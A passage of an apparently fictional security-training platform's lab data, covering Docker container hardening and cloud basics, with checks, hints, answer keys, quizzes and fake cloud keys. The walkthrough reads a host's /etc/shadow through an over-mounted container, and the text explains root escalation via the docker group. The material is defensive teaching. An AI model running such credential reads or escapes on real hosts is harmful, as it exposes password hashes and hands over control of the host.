100</code>."},{k:"if",cond:"running(api) && boxLike(api, HostConfig.SecurityOpt, /no-new/) && !boxis(api, HostConfig.Memory, 134217728)",html:"The limit for memory is missing: <code>--memory 128m</code>."},{k:"if",cond:"running(api) && boxLike(api, HostConfig.SecurityOpt, /no-new/) && !boxLike(api, HostConfig.PortBindings, /127\\.0\\.0\\.1/)",html:"The port has to be reachable from files01 only: <code>-p 127.0.0.1:8080:8080</code>."}],hints:["Every wish in the task is one option. The table in the lesson has them all.","<code>--cap-drop ALL</code>, <code>--read-only</code>, <code>--security-opt no-new-privileges</code>, <code>--memory 128m</code>, <code>--pids-limit 100</code>, <code>-p 127.0.0.1:8080:8080</code>. All of them stand before the name of the image.","<code>docker rm -f api</code>, and then the long command in the answer below."],learnHtml:"The API answers questions and stores nothing on its disk. So it needs no special rights at all. If somebody finds a hole in it one day, there is not much to do in there.",answer:{cmds:["docker rm -f api","docker run -d --name api -p 127.0.0.1:8080:8080 --cap-drop ALL --read-only --security-opt no-new-privileges --memory 128m --pids-limit 100 registry.harbourline.lab/berth-api:1.5"]},titleHtml:"Now start <code>api</code> again, with as few rights as possible: no capabilities, a read-only file system, <code>no-new-privileges</code>, at most 128 MB of memory, and at most 100 processes",detailHtml:"It still needs its port, <code>127.0.0.1:8080:8080</code>."},{id:"test",title:"Test it. The API must still answer, and `touch /tmp/x` in the container must fail",type:"simulated_state",condition:"tried(/docker (container )?exec .*api .*touch/) && web ~ /^200 api/ && boxis(api, HostConfig.ReadonlyRootfs, true)",after:"harden",see:{t:"As few rights as possible",id:"s-as-few-rights-as-possible"},near:[{k:"if",cond:"web ~ /^200 api/",html:"The API answers. Now the other half: <code>docker exec api touch /tmp/x</code>."}],hints:["Ask the API with <code>curl localhost:8080</code>.","Then try to make a file in the container with <code>docker exec</code>.","<code>curl localhost:8080</code>, <code>docker exec api touch /tmp/x</code>. It must say: Read-only file system."],learnHtml:"Security that breaks the service will be switched off by the next person. So test both: what must work, and what must not.",answer:{cmds:["curl localhost:8080","docker exec api touch /tmp/x"]},titleHtml:"Test it. The API must still answer, and <code>touch /tmp/x</code> in the container must fail"}],flags:[],quiz:[{id:"q1",prompt:"Why is a container a thinner wall than a virtual machine?",options:["Its image is smaller, so less can be checked","It has no password for the user root","It runs only for a short time","It shares the kernel of the host"],correct:3,explanation:"A hole in the kernel is a hole for all containers. A virtual machine has a kernel of its own, and a hypervisor around it.",promptHtml:"Why is a container a thinner wall than a virtual machine?",optionsHtml:["Its image is smaller, so less can be checked","It has no password for the user root","It runs only for a short time","It shares the kernel of the host"],explHtml:"A hole in the kernel is a hole for all containers. A virtual machine has a kernel of its own, and a hypervisor around it."},{id:"q2",prompt:"A web page to manage containers wants `/var/run/docker.sock`. What do you give it?",options:["A faster connection","The right to read the list of containers","Control over the whole host, as root","Access to its own container"],correct:2,explanation:"With the socket, a program can start a container that mounts the whole disk. A mount with `:ro` does not help, because orders can still be sent through it.",promptHtml:"A web page to manage containers wants <code>/var/run/docker.sock</code>. What do you give it?",optionsHtml:["A faster connection","The right to read the list of containers","Control over the whole host, as root","Access to its own container"],explHtml:"With the socket, a program can start a container that mounts the whole disk. A mount with <code>:ro</code> does not help, because orders can still be sent through it."},{id:"q3",prompt:"A token was in a layer of an image that others have pulled. What do you do first?",options:["Delete the file in the next layer of the image","Make the repository private from now on","Rename the image, so that nobody finds it","Make the token invalid, and issue a new one"],correct:3,explanation:"Somebody may have copied it already. A secret that has been out is burnt. Clean the image afterwards.",promptHtml:"A token was in a layer of an image that others have pulled. What do you do first?",optionsHtml:["Delete the file in the next layer of the image","Make the repository private from now on","Rename the image, so that nobody finds it","Make the token invalid, and issue a new one"],explHtml:"Somebody may have copied it already. A secret that has been out is burnt. Clean the image afterwards."},{id:"q4",prompt:"What does `--cap-drop ALL` do?",options:["It closes all ports that were published","It removes the limits for memory and processor","It stops all containers on the host","It takes away the special rights of root"],correct:3,explanation:"If a program really needs one, give back only that one, for example `--cap-add NET_BIND_SERVICE`.",promptHtml:"What does <code>--cap-drop ALL</code> do?",optionsHtml:["It closes all ports that were published","It removes the limits for memory and processor","It stops all containers on the host","It takes away the special rights of root"],explHtml:"If a program really needs one, give back only that one, for example <code>--cap-add NET_BIND_SERVICE</code>."},{id:"q5",prompt:"A scan shows no known holes in your image. Is it safe?",options:["No, a scan says nothing about an image at all","Yes, until a new version of the image appears","Only against holes that are known today","Yes, if it has fewer than 100 packages"],correct:2,explanation:"New holes are found every day in old packages. Scan again regularly, and rebuild images often.",promptHtml:"A scan shows no known holes in your image. Is it safe?",optionsHtml:["No, a scan says nothing about an image at all","Yes, until a new version of the image appears","Only against holes that are known today","Yes, if it has fewer than 100 packages"],explHtml:"New holes are found every day in old packages. Scan again regularly, and rebuild images often."},{id:"q6",prompt:"Who can become root on a server with docker?",options:["Only the user root","Only members of the group `sudo`","Members of the group `docker`","Everybody who may log in, because docker has no users"],correct:2,explanation:"One command is enough: `docker run -v /:/host ...`. Membership in this group is as powerful as root, without a password.",promptHtml:"Who can become root on a server with docker?",optionsHtml:["Only the user root","Only members of the group <code>sudo</code>","Members of the group <code>docker</code>","Everybody who may log in, because docker has no users"],explHtml:"One command is enough: <code>docker run -v /:/host ...</code>. Membership in this group is as powerful as root, without a password."}],groups:[{title:"Look around",checks:["users","caps","priv","sock","disk"]},{title:"Close the doors",checks:["remove","backup"]},{title:"Look into the images",checks:["scan","update","secret","gate"]},{title:"Lock it down",checks:["harden","test"]}],walk:`<ol>
<li><code>docker inspect -f &#39;{{.Name}} {{.Config.User}}&#39; $(docker ps -q)</code>: api</li>
<li><code>docker exec site grep CapEff /proc/1/status</code>, <code>capsh --decode=...</code>: 14</li>
<li><code>docker inspect -f &#39;{{.Name}} {{.HostConfig.Privileged}}&#39; $(docker ps -q)</code>: agent</li>
<li><code>docker inspect -f &#39;{{.Name}} {{range .Mounts}}{{.Source}} {{end}}&#39; $(docker ps -q)</code>: panel</li>
<li><code>docker exec backup cat /host/etc/shadow</code></li>
<li><code>docker rm -f agent panel</code></li>
<li><code>docker rm -f backup</code>, <code>docker run -d --name backup -v /srv/share:/data:ro alpine:3.20 sleep 999999</code></li>
<li><code>hullscan image --severity CRITICAL nginx:1.16</code>: 3</li>
<li><code>docker rm -f site</code>, <code>docker run -d --name site -p 8090:80 nginx:1.27-alpine</code></li>
<li><code>docker history --no-trunc gate:1</code>: the token</li>
<li>Repair <code>~/gate/Dockerfile</code>, <code>docker build -t gate:2 ~/gate</code></li>
<li><code>docker rm -f api</code>, and the long command from above</li>
<li><code>curl localhost:8080</code>, <code>docker exec api touch /tmp/x</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Where the wall around a container is thin</li>
<li>How to find containers that can take over the host</li>
<li>How to scan images for known holes and forgotten secrets</li>
<li>How to start a container with as few rights as possible</li>
</ul>
<p>You test your own server here, with written permission. Never do this on a system that belongs to somebody else.</p>
<h2 id="s-a-thin-wall">A thin wall</h2>
<p>A container is a normal process with a limited view. All containers share the <strong>kernel</strong> of the host. If somebody breaks into the program in a container, they are in a small room. The question of this lab is: how strong are its walls, and did somebody leave the door open? Leaving a container and reaching the host is called a <strong>container escape</strong>.</p>
<p>Most escapes in real life need no clever attack. They use a door that an administrator has opened.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Dangerous option</th>
<th>What it gives away</th>
</tr>
</thead>
<tbody><tr>
<td><code>--privileged</code></td>
<td>All rights of root, all devices, no filters. Hardly a container any more</td>
</tr>
<tr>
<td><code>-v /:/host</code></td>
<td>The whole disk of the host</td>
</tr>
<tr>
<td><code>-v /var/run/docker.sock:...</code></td>
<td>Docker itself: it can start any container, also a privileged one</td>
</tr>
<tr>
<td><code>--pid host</code>, <code>--network host</code></td>
<td>The processes, or the network, of the host</td>
</tr>
<tr>
<td><code>--cap-add SYS_ADMIN</code></td>
<td>A right that is almost as good as root</td>
</tr>
</tbody></table></div>
<p><code>docker inspect</code> tells you all of this. With a <strong>format</strong>, you can ask many containers at once:</p>
<pre><code>docker inspect -f &#39;{{.Name}} {{.Config.User}}&#39; $(docker ps -q)
docker inspect -f &#39;{{.Name}} {{.HostConfig.Privileged}}&#39; $(docker ps -q)
docker inspect -f &#39;{{.Name}} {{range .Mounts}}{{.Source}} {{end}}&#39; $(docker ps -q)
</code></pre>
<p><code>$(docker ps -q)</code> puts in the ids of all running containers.</p>
<blockquote>
<p>Members of the group <code>docker</code> can give all these orders. So this group is as powerful as root. Put only administrators in it.</p>
</blockquote>
<h2 id="s-root-and-capabilities">Root and capabilities</h2>
<p>Many images run their program as root. An empty <code>User</code> in <code>docker inspect</code> means root. It is the <strong>same</strong> root as on the host, uid 0, only with fewer rights. If it gets out, or finds a mounted folder, it is root there.</p>
<p>Linux divides the power of root into about 40 <strong>capabilities</strong>. Docker gives a container only 14 of them:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Capability</th>
<th>Allows</th>
</tr>
</thead>
<tbody><tr>
<td><code>CHOWN</code></td>
<td>Give files to somebody else</td>
</tr>
<tr>
<td><code>NET_BIND_SERVICE</code></td>
<td>Ports below 1024</td>
</tr>
<tr>
<td><code>NET_RAW</code></td>
<td>Raw packets, for <code>ping</code>, but also for tricks in the network</td>
</tr>
<tr>
<td><code>SETUID</code>, <code>SETGID</code></td>
<td>Become another user</td>
</tr>
<tr>
<td><code>SYS_ADMIN</code> (not given)</td>
<td>Mount disks, and much more</td>
</tr>
</tbody></table></div>
<p>A process shows its set in <code>/proc/PID/status</code> as a number, in the line <code>CapEff</code> (effective). <code>capsh</code> translates it:</p>
<pre><code>docker exec site grep CapEff /proc/1/status
capsh --decode=00000000a80425fb
</code></pre>
<p>A normal user has none: <code>CapEff: 0000000000000000</code>.</p>
<h2 id="s-holes-and-secrets-in-images">Holes and secrets in images</h2>
<p>An image is a frozen copy of many packages. The world finds new holes in them, and the image never changes. A <strong>scanner</strong> compares the packages with a database of known holes. Each hole has a number, such as CVE-2022-37434, and a severity. Common free scanners are Trivy and Grype. In this lab, you use an invented one, <code>hullscan</code>, which works in the same way with a small sample database.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Looks for</th>
</tr>
</thead>
<tbody><tr>
<td><code>hullscan image nginx:1.16</code></td>
<td>Known holes, with the version that repairs them</td>
</tr>
<tr>
<td><code>hullscan image --severity CRITICAL,HIGH ...</code></td>
<td>Only the worst</td>
</tr>
<tr>
<td><code>hullscan secrets gate:1</code></td>
<td>Passwords and tokens in the layers</td>
</tr>
<tr>
<td><code>hullscan file Dockerfile</code></td>
<td>Bad habits in a Dockerfile</td>
</tr>
</tbody></table></div>
<p>The repair is nearly always the same: take a newer image, and build again. Do not repair packages in a running container, because the next one is made from the old image.</p>
<p>A secret in <code>ENV</code>, or in a file that was copied, stays in its <strong>layer</strong>, even when a later step deletes it. <code>docker history --no-trunc IMAGE</code> shows it to everybody. So give secrets at the start, not in the build: with <code>-e</code>, with <code>--env-file</code>, or better, as a file or from a secret store. And if one has been out: <strong>make it invalid first</strong>, then clean up.</p>
<h2 id="s-as-few-rights-as-possible">As few rights as possible</h2>
<p>This is the principle of <strong>least privilege</strong>: a program gets what it needs for its work, and nothing more.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>USER app</code> in the Dockerfile, or <code>--user 10001</code></td>
<td>Not root</td>
</tr>
<tr>
<td><code>--cap-drop ALL</code></td>
<td>No capabilities. Give back single ones with <code>--cap-add</code></td>
</tr>
<tr>
<td><code>--read-only</code></td>
<td>Nobody can change the program or leave files. Add <code>--tmpfs /tmp</code> if it needs a place to write</td>
</tr>
<tr>
<td><code>--security-opt no-new-privileges</code></td>
<td>Programs with setuid cannot raise their rights</td>
</tr>
<tr>
<td><code>--memory 128m</code>, <code>--cpus 1</code></td>
<td>One container cannot eat the whole server</td>
</tr>
<tr>
<td><code>--pids-limit 100</code></td>
<td>Stops a flood of processes, a <strong>fork bomb</strong></td>
</tr>
<tr>
<td><code>-p 127.0.0.1:8080:8080</code></td>
<td>Only for the host</td>
</tr>
<tr>
<td><code>-v /srv/share:/data:ro</code></td>
<td>One folder, only to read</td>
</tr>
</tbody></table></div>
<pre><code>docker run -d --name api -p 127.0.0.1:8080:8080 \\
  --cap-drop ALL --read-only --security-opt no-new-privileges \\
  --memory 128m --pids-limit 100 registry.harbourline.lab/berth-api:1.5
</code></pre>
<p>Always test afterwards. If a program does not start, <code>docker logs</code> says what it misses. nginx, for example, wants to write to <code>/var/cache/nginx</code>.</p>
<p>Docker also uses <strong>seccomp</strong> by default, a filter that blocks dangerous calls to the kernel. Leave it on. <code>--privileged</code> switches it off.</p>
<h2 id="s-how-a-defender-notices">How a defender notices</h2>
<ul>
<li>New containers with <code>--privileged</code> or with the docker socket. A monthly <code>docker inspect</code> is a start</li>
<li>A shell, <code>wget</code> or <code>apk</code> in a container that should run only one program</li>
<li>Containers with images that nobody at the company knows</li>
<li>The free script <strong>Docker Bench for Security</strong> checks a host against the CIS Benchmark, a list of good settings</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/190/final" target="_blank" rel="noopener noreferrer">NIST SP 800-190, Application Container Security Guide</a></li>
<li><a href="https://docs.docker.com/engine/security/" target="_blank" rel="noopener noreferrer">Docker security</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">OWASP Docker Security Cheat Sheet</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"leakyvessels",title:"The ship with a hole called runc",story:"In 2019, researchers showed that a container could overwrite runc, the small program that starts containers on nearly every server, from the inside. The hole got the number CVE-2019-5736. In 2024 came Leaky Vessels, again with runc. Even good ships need a dry dock.",clue:"Look for the little program that starts all containers: ask `runc` for its version.",when:"tried(/\\brunc\\b/)",link:["CVE-2019-5736","https://nvd.nist.gov/vuln/detail/CVE-2019-5736"],clueHtml:"Look for the little program that starts all containers: ask <code>runc</code> for its version."},{id:"berferd",title:"Berferd in the box",story:"In 1991, a stranger tried to break into a gateway at Bell Labs. Bill Cheswick did not lock him out. He built a cage with chroot, an old ancestor of containers, let the visitor play in it for months, and watched. He called him Berferd, and wrote it all down.",clue:"An old visitor may still have an account here. Ask `id` about `berferd`.",when:"tried(/\\bberferd\\b/)",link:["An Evening with Berferd","https://www.cerias.purdue.edu/apps/reports_and_papers/view/1007"],clueHtml:"An old visitor may still have an account here. Ask <code>id</code> about <code>berferd</code>."},{id:"tesla",title:"Somebody else's electricity",story:"In 2018, a security company found that the control panel for the containers of a well-known maker of electric cars was open on the internet, without a password. Others had been there before. Quietly, and with a low load to stay unseen, they were mining cryptocurrency.",clue:"Miners love cheap power. Look for the word `miner` in the processes, or in any list of containers.",when:"tried(/miner/)",link:["Cryptojacking","https://en.wikipedia.org/wiki/Cryptojacking"],clueHtml:"Miners love cheap power. Look for the word <code>miner</code> in the processes, or in any list of containers."}]},{schema_version:1,id:"12-cloud-basics",title:"Somebody else's computer",summary:"What a cloud is, where it is, what it costs, and who is responsible for what. A first tour with the console and the command line.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["cloud","regions","cli","shared-responsibility","costs"],objectives:["Say what you rent in a cloud and what stays your own job","Find your way in a cloud console","Work with the command line of a provider","Tell regions and zones apart","Read what things cost"],standards:{nist:["SP 800-145","SP 800-210"],cis:["Control 1","Control 15"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["cloud"],apps:["terminal","console","editor","guide"],open:["console"],banner:!1,notify:{title:"We have a cloud now",body:"From Mary: last year somebody opened an account at Skerry Cloud. I get a bill every month, and I do not know for what. Please look around. You may see everything, but not change anything. Your key is in ~/skerry-key.txt.",icon:"report"},files:[{path:"/home/learner/skerry-key.txt",mode:"600",content:`For learner, account Harbourline. Keep it for yourself.

Access key ID:      SKAK7Q2M9XH4T8LW3RBN
Secret access key:  9fK2vXw7LrTq4ZsYb8NcHd3PmGj6RaEu5VxQk1Wt
Region:             north-1
`}],cloud:{creds:!1,users:[{name:"learner",policies:["ReadOnlyAccess"],mfa:!0,console:!0,last:0,age:1,keys:[{id:"SKAK7Q2M9XH4T8LW3RBN",secret:"9fK2vXw7LrTq4ZsYb8NcHd3PmGj6RaEu5VxQk1Wt",age:1}]},{name:"ops",policies:["AdministratorAccess"],mfa:!0,console:!0,last:3,keys:[{age:40,used:1}]},{name:"martin",policies:["ComputeFullAccess"],mfa:!0,console:!0,last:34}],sgs:[{name:"web-sg",desc:"Web servers",in:["22 203.0.113.20/32","80 0.0.0.0/0"]},{name:"db-sg",desc:"Databases",in:["5432 web-sg"]},{name:"cam-sg",region:"west-1",desc:"Camera page",in:["80 0.0.0.0/0"]}],instances:[{name:"tide-web",type:"s1.small",sgs:["web-sg"],web:`<h1>Tides</h1>
<p>High water at 14:20</p>
`,age:210,encrypted:!0},{name:"tide-db",type:"s1.medium",sgs:["db-sg"],subnet:"default-b",ports:[5432],age:210,encrypted:!0,disk:40},{name:"old-test",type:"m1.xlarge",sgs:["default"],age:34,by:"martin",encrypted:!0,cpu:0},{name:"demo-1",type:"s1.micro",sgs:["web-sg"],state:"stopped",age:160,encrypted:!0},{name:"demo-2",type:"s1.micro",sgs:["web-sg"],state:"stopped",age:158,encrypted:!0},{name:"pier-cam",type:"s1.nano",region:"west-1",sgs:["cam-sg"],image:"img-ubuntu2004",web:`<h1>Pier 4</h1>
`,age:380,encrypted:!0}],buckets:[{name:"harbourline-docs",objects:[{key:"tides/2026.csv",body:`day,high,low
2026-11-18,14:20,08:05
`},{key:"readme.txt",body:`Documents of Harbourline
`}]},{name:"harbourline-logs",objects:[{key:"audit/2026-11-17.json.gz",size:48211}]}],costs:{days:48,base:{compute:7.9,storage:.21,network:1.1}},events:[{t:"2026-10-15 08:02:11",user:"martin",service:"compute",op:"RunInstances",agent:"console.skerry.example",params:{name:"old-test",instanceType:"m1.xlarge"}},{t:"2026-11-15 07:31:40",user:"ops",service:"compute",op:"StopInstances",params:{instanceIds:["demo-2"]}},{t:"2026-11-17 15:12:02",user:"ops",service:"identity",op:"CreateUser",params:{userName:"learner"}}]}},checks:[{id:"region",title:"Look around in the Cloud Console. Three servers run in `north-1`. One more server runs in another region. In which one?",type:"answer_submitted",prompt:"Region",accept:["west-1","west-1, galway","galway"],see:{t:"Regions and zones",id:"s-regions-and-zones"},near:[{k:"ans",v:"south-1",html:"Nothing runs in Porto. Look at the third region."},{k:"ans",v:"north-1",html:"That is the region with the other servers."}],hints:["The Console Home has a list with all regions.","Or change the region at the top right, and open Compute, Instances.","The server <code>pier-cam</code> runs in <strong>west-1</strong>, in Galway."],learnHtml:"The console shows one region at a time, and starts with <code>north-1</code>. Whatever is somewhere else, you do not see. Forgotten servers love such places.",answer:{v:"west-1"},titleHtml:"Look around in the Cloud Console. Three servers run in <code>north-1</code>. One more server runs in another region. In which one?"},{id:"size",title:"Open the server `tide-web`. How much memory does it have?",type:"answer_submitted",prompt:"Memory in GB",accept:["2","2 gb","2gb","2 gib"],see:{t:"The console",id:"s-the-console"},near:[{k:"ans",v:"1",html:"That is the number of processors, vCPU. Memory stands behind it."},{k:"ans",v:"4",html:"That is <code>tide-db</code>. You need <code>tide-web</code>."}],hints:["Choose the region north-1, then Compute, Instances, and click the name <code>tide-web</code>.","The line Type in the details says it all.","<code>tide-web</code> is of the type s1.small, with 1 vCPU and <strong>2</strong> GB of memory."],learnHtml:"A server has a <strong>type</strong>, which decides about processors, memory and price. The names of types look strange at first. The details translate them.",answer:{v:"2"},titleHtml:"Open the server <code>tide-web</code>. How much memory does it have?"},{id:"zone",title:"A region has several zones. In which zone is the database server `tide-db`?",type:"answer_submitted",prompt:"Zone",accept:["north-1b"],see:{t:"Regions and zones",id:"s-regions-and-zones"},near:[{k:"ans",v:"north-1",html:"That is the region. The zone has one letter more."},{k:"ans",v:"north-1a",html:"That is the zone of <code>tide-web</code>."}],hints:["Open the server <code>tide-db</code>, and its tab Networking.","Or look at Network, Map: every subnet belongs to one zone.","It is in the zone <strong>north-1b</strong>."],learnHtml:"If the building with the database has a power cut, the web server in another zone goes on. It cannot do much without its data, of course. A copy of the database in a second zone would help.",answer:{v:"north-1b"},titleHtml:"A region has several zones. In which zone is the database server <code>tide-db</code>?"},{id:"login",title:"Now the command line. Give `skerry` your key and the region `north-1`. Then ask it who you are",detail:"The key is in `~/skerry-key.txt`. The command `skerry configure` asks for everything.",type:"simulated_state",condition:"exists(/home/learner/.skerry/credentials) && cloud-last ~ /^learner identity get-caller-identity ok/",see:{t:"The command line",id:"s-the-command-line"},near:[{k:"if",cond:"exists(/home/learner/.skerry/credentials)",html:"Now test the key: <code>skerry identity get-caller-identity</code>. If the cloud does not like the signature, copy the secret again."},{k:"cmd",re:"^skerry identity get-caller-identity",fl:"",html:"&quot;Unable to locate credentials&quot; means that the command has no key yet. Run <code>skerry configure</code>."}],hints:["Read the key with <code>cat ~/skerry-key.txt</code>. Then start <code>skerry configure</code>, and answer the questions. The last one may stay empty.","The question &quot;who am I&quot; is <code>skerry identity get-caller-identity</code>.","You can also set the values one by one, as in the answer below. Copy the secret with the mouse."],learnHtml:"The command needs to know who you are. It reads your key from the folder <code>~/.skerry</code>. The first question to a new key is always: who am I?",answer:{cmds:["skerry configure set access_key_id SKAK7Q2M9XH4T8LW3RBN","skerry configure set secret_access_key 9fK2vXw7LrTq4ZsYb8NcHd3PmGj6RaEu5VxQk1Wt","skerry configure set region north-1","skerry identity get-caller-identity"]},titleHtml:"Now the command line. Give <code>skerry</code> your key and the region <code>north-1</code>. Then ask it who you are",detailHtml:"The key is in <code>~/skerry-key.txt</code>. The command <code>skerry configure</code> asks for everything."},{id:"account",title:"Every account has a number. Which one is it here?",type:"answer_submitted",prompt:"Account",accept:["482019375566"],see:{t:"Rights, and who did what",id:"s-rights-and-who-did-what"},near:[],hints:["It is in the answer to your last command.","The line <code>Account</code>, twelve digits.","The account is <strong>482019375566</strong>."],learnHtml:"The number of the account is in every full name of a resource. It is not secret, but you will need it for support, and in policies.",answer:{v:"482019375566"},titleHtml:"Every account has a number. Which one is it here?"},{id:"list",title:"Show the servers of `north-1` as a table with only the name, the state and the type",type:"simulated_state",condition:"typed(/skerry .*describe-instances.*--query.*(Name|State|InstanceType).*/) && typed(/describe-instances.*--output[ =]table/)",see:{t:"The command line",id:"s-the-command-line"},near:[{k:"cmd",re:"describe-instances$",fl:"",html:"This is the full answer, in JSON. Cut out what you need with <code>--query</code>."},{k:"cmd",re:"describe-instances.*--query(?!.*table)",fl:"",html:"Good query. Now add <code>--output table</code>."},{k:"cmd",re:"--output table(?!.*query)",fl:"",html:"A table with everything in it. Choose three columns with <code>--query</code>."}],hints:["<code>skerry compute describe-instances</code> is the list. Try it first without options.","The query <code>Instances[].{Name:Name,State:State.Name,Type:InstanceType}</code> makes three columns. Add <code>--output table</code>.","<code>skerry compute describe-instances --query &quot;Instances[].{Name:Name,State:State.Name,Type:InstanceType}&quot; --output table</code>"],learnHtml:"The full answer is long, because it says everything. With <code>--query</code> you choose, and with <code>--output table</code> you can read it. This way, you ask the same question every morning in one second.",answer:{cmds:['skerry compute describe-instances --query "Instances[].{Name:Name,State:State.Name,Type:InstanceType}" --output table']},titleHtml:"Show the servers of <code>north-1</code> as a table with only the name, the state and the type"},{id:"region2",title:"Your key works in all regions. List the servers of `west-1`, without changing your settings",type:"simulated_state",condition:"typed(/skerry .*(--region[ =]west-1.*describe-instances|describe-instances.*--region[ =]west-1)/)",see:{t:"The command line",id:"s-the-command-line"},near:[{k:"cmd",re:"configure set region",fl:"",html:"That changes it for all commands from now on. Set it back to north-1, and use <code>--region</code>."}],hints:["Which option names the region?","<code>--region west-1</code>, together with the same command as before.","<code>skerry compute describe-instances --region west-1</code>"],learnHtml:"You do not have to change your settings for one question. An option on the command line is stronger than the file.",answer:{cmds:["skerry compute describe-instances --region west-1"]},titleHtml:"Your key works in all regions. List the servers of <code>west-1</code>, without changing your settings"},{id:"old",title:"The provider takes care of the machines, but the system on a server is your job. One server uses an image that gets no free updates any more. Which server?",type:"answer_submitted",prompt:"Name",accept:["pier-cam"],see:{t:"Who is responsible",id:"s-who-is-responsible"},near:[{k:"ans",v:"tide-web",html:"This one has Ubuntu 24.04, which gets updates until 2029. Look at all regions."}],hints:["The details of a server name its image. In JSON, it is <code>ImageId</code>.","<code>skerry compute describe-images</code> tells you what is behind an id. <code>img-ubuntu2004</code> is the old one.","In west-1, <strong>pier-cam</strong> still runs Ubuntu 20.04."],learnHtml:"The provider keeps the hall cool and the hypervisor up to date. It does not touch your Linux. Ubuntu 20.04 got its last free security updates in May 2025. A server with it is slowly collecting holes.",answer:{v:"pier-cam"},titleHtml:"The provider takes care of the machines, but the system on a server is your job. One server uses an image that gets no free updates any more. Which server?"},{id:"deny",title:"Nobody seems to need `old-test`. Try to stop it. What does the cloud say?",type:"simulated_state",condition:"denied stop-instances == AccessDenied",see:{t:"Rights, and who did what",id:"s-rights-and-who-did-what"},near:[{k:"cmd",re:"terminate-instances",fl:"",html:"Terminate would delete it for ever! Good that you have no right to do it. Try <code>stop-instances</code>."}],hints:["In the console: Compute, Instances, tick the box in front of <code>old-test</code>, Stop.","In the terminal: <code>skerry compute stop-instances --instance-ids</code> with the name or the id.","<code>skerry compute stop-instances --instance-ids old-test</code> ends with AccessDenied."],learnHtml:"You have the policy ReadOnlyAccess. It allows looking, and nothing else. So you cannot break anything by accident, and neither can somebody who steals your key.",answer:{cmds:["skerry compute stop-instances --instance-ids old-test"]},titleHtml:"Nobody seems to need <code>old-test</code>. Try to stop it. What does the cloud say?"},{id:"event",title:"Your attempt was written down. Find it in the audit log. Which error code does the event have?",type:"answer_submitted",prompt:"Error code",accept:["accessdenied","access denied"],see:{t:"Rights, and who did what",id:"s-rights-and-who-did-what"},near:[{k:"ans",v:"403",html:"That is the number of the HTTP answer. The event has a word."}],hints:["Open Audit log in the console, and click your event StopInstances.","Or: <code>skerry audit lookup-events --max-items 3</code>","The <code>ErrorCode</code> is <strong>AccessDenied</strong>."],learnHtml:"The audit log keeps failed attempts, too. For a defender, they are gold: many refusals in a short time can mean that somebody tries out a stolen key.",answer:{v:"accessdenied"},titleHtml:"Your attempt was written down. Find it in the audit log. Which error code does the event have?"},{id:"who",title:"The log also knows who started `old-test`. Who was it?",type:"answer_submitted",prompt:"User",accept:["martin"],see:{t:"Rights, and who did what",id:"s-rights-and-who-did-what"},near:[{k:"ans",v:"ops",html:"The team ops stopped <code>demo-2</code>. Look for RunInstances."}],hints:["A new server is made with the operation RunInstances. Search for it in the event history.","<code>skerry audit lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=RunInstances</code>","It was <strong>martin</strong>, on 15 October."],learnHtml:"Before you complain about a strange server, ask the log. It knows who, when, and from which address.",answer:{v:"martin"},titleHtml:"The log also knows who started <code>old-test</code>. Who was it?"},{id:"money",title:"Now the question of Mary. What does `old-test` cost in a full month, in whole euros?",detail:"Look under Billing, Running costs, or ask `skerry billing get-estimate`.",type:"answer_submitted",prompt:"Euros",accept:["146","€146","146 euros","146.00","€146.00"],see:{t:"What it costs",id:"s-what-it-costs"},near:[{k:"ans",v:"0.2",html:"That is the price of one hour. A month has about 730."},{k:"ans",v:"0.20",html:"That is the price of one hour. A month has about 730."},{k:"ans",v:"144",html:"You took 30 days. Providers count with 730 hours, the average month."},{k:"ans",v:"148.8",html:"You took 31 days. Providers count with 730 hours, the average month."}],hints:["Billing, Running costs, lists everything that exists, the most expensive first.","You can also calculate: €0.20 an hour, and 730 hours.","<code>old-test</code> costs about <strong>146</strong> euros a month."],learnHtml:"A server that does nothing costs as much as one that works hard. This one has four processors and 16 GB, for a test that ended weeks ago. Mary will like this answer.",answer:{v:"146"},titleHtml:"Now the question of Mary. What does <code>old-test</code> cost in a full month, in whole euros?",detailHtml:"Look under Billing, Running costs, or ask <code>skerry billing get-estimate</code>."}],flags:[],quiz:[{id:"q1",prompt:"You rent a virtual server. A hole is found in the Linux on it. Who has to update it?",options:["The provider","You","Nobody, a cloud is always safe","The maker of the processor"],correct:1,explanation:"With servers, the provider looks after the building, the hardware and the hypervisor. The system, the programs, the settings and the data are yours.",promptHtml:"You rent a virtual server. A hole is found in the Linux on it. Who has to update it?",optionsHtml:["The provider","You","Nobody, a cloud is always safe","The maker of the processor"],explHtml:"With servers, the provider looks after the building, the hardware and the hypervisor. The system, the programs, the settings and the data are yours."},{id:"q2",prompt:"What is an availability zone?",options:["A group of users who share the same rights","The hours in which the support of the provider answers","One or more separate data centres of a region","A country whose laws apply to your data there"],correct:2,explanation:"Zones of a region are near each other, but separate. If one burns down, the others go on. So important things run in two zones.",promptHtml:"What is an availability zone?",optionsHtml:["A group of users who share the same rights","The hours in which the support of the provider answers","One or more separate data centres of a region","A country whose laws apply to your data there"],explHtml:"Zones of a region are near each other, but separate. If one burns down, the others go on. So important things run in two zones."},{id:"q3",prompt:"Your list of servers is empty, but the bill is not. What do you check first?",options:["The browser","The password","Whether the internet works","The selected region"],correct:3,explanation:"Consoles and commands show one region at a time. Forgotten and unwanted servers are often in a region that nobody looks at.",promptHtml:"Your list of servers is empty, but the bill is not. What do you check first?",optionsHtml:["The browser","The password","Whether the internet works","The selected region"],explHtml:"Consoles and commands show one region at a time. Forgotten and unwanted servers are often in a region that nobody looks at."},{id:"q4",prompt:"An e-mail service that you use in the browser, and somebody else runs completely. What is it called?",options:["PaaS","IaaS","SaaS","On premises"],correct:2,explanation:"Software as a Service. You look after your data, the accounts, and the settings. All the rest is the job of the provider.",promptHtml:"An e-mail service that you use in the browser, and 